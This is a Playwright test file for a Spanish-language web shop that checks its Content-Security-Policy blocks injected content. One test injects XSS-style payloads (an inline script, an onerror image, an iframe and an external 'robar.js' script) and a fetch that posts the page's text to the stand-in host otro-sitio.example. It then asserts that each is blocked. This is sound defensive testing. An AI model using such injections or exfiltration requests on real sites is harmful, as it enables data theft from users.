import { expect, test } from '@playwright/test'
import { ANA, entrar, producto, simularApi, simularStripe } from './api-simulada'

/** Anota lo que el navegador bloquea por las reglas del HTML (Content-Security-Policy). */
async function anotarBloqueos(page) {
  const bloqueos = []
  await page.exposeFunction('anotarBloqueo', (bloqueo) => bloqueos.push(bloqueo))
  await page.addInitScript(() => {
    document.addEventListener('securitypolicyviolation', ({ effectiveDirective: regla, blockedURI: que }) => window.anotarBloqueo(`${regla}: ${que.replace(/\/$/, '')}`))
  })
  return bloqueos
}

test('las reglas de seguridad no estorban en ninguna página', async ({ page }) => {
  const bloqueos = await anotarBloqueos(page)
  await simularApi(page, { productos: { 'producto-1': producto(1) } })
  await simularStripe(page)
  await entrar(page)
  await page.route('**/api/orders**', (route) => route.fulfill({ json: { data: [], meta: { current_page: 1, last_page: 1 } } }))

  for (const ruta of ['/', '/producto/producto-1', '/producto/sony-wh-1000xm5/', '/santi/', '/proyecto/', '/panel/', '/panel/inventario', '/favoritos', '/comparar', '/privacidad', '/creditos', '/recuperar', '/admin/login']) {
    await page.goto(ruta)
    await expect(page.getByRole('heading', { level: 1 }).first(), ruta).toBeVisible()
  }

  // El pago carga Stripe, y los avisos traen sus propios estilos.
  await page.goto('/tienda?checkout=true')
  await page.getByRole('button', { name: 'Rellenar con datos inventados' }).click()
  await page.getByLabel('Teléfono').fill('')
  await page.getByRole('button', { name: /^Confirmar/ }).evaluate((boton) => { boton.form.noValidate = true })
  await page.getByRole('button', { name: /^Confirmar/ }).click()
  await expect(page.getByRole('dialog', { name: 'Faltan datos' })).toBeVisible()
  expect(bloqueos).toEqual([])
})

test('un script metido en la página no corre ni puede mandar nada afuera', async ({ page }) => {
  const bloqueos = await anotarBloqueos(page)
  await simularApi(page)
  await entrar(page, ANA)
  await page.goto('/privacidad')
  await expect(page.getByRole('heading', { level: 1 })).toBeVisible()

  await page.evaluate(() => {
    const escrito = document.createElement('script')
    escrito.textContent = 'window.entro = true'
    const deAfuera = document.createElement('script')
    deAfuera.src = 'https://otro-sitio.example/robar.js'
    document.body.append(escrito, deAfuera)
    document.body.insertAdjacentHTML('beforeend', '<img src="/no-existe.png" onerror="window.entro = true"><iframe src="https://otro-sitio.example/"></iframe>')
    return fetch('https://otro-sitio.example/', { method: 'POST', body: document.body.innerText }).catch(() => {})
  })
  await expect.poll(() => bloqueos.toSorted()).toEqual([
    'connect-src: https://otro-sitio.example',
    'frame-src: https://otro-sitio.example',
    'script-src-attr: inline',
    'script-src-elem: https://otro-sitio.example/robar.js',
    'script-src-elem: inline',
  ])
  expect(await page.evaluate(() => window.entro)).toBeUndefined()
})
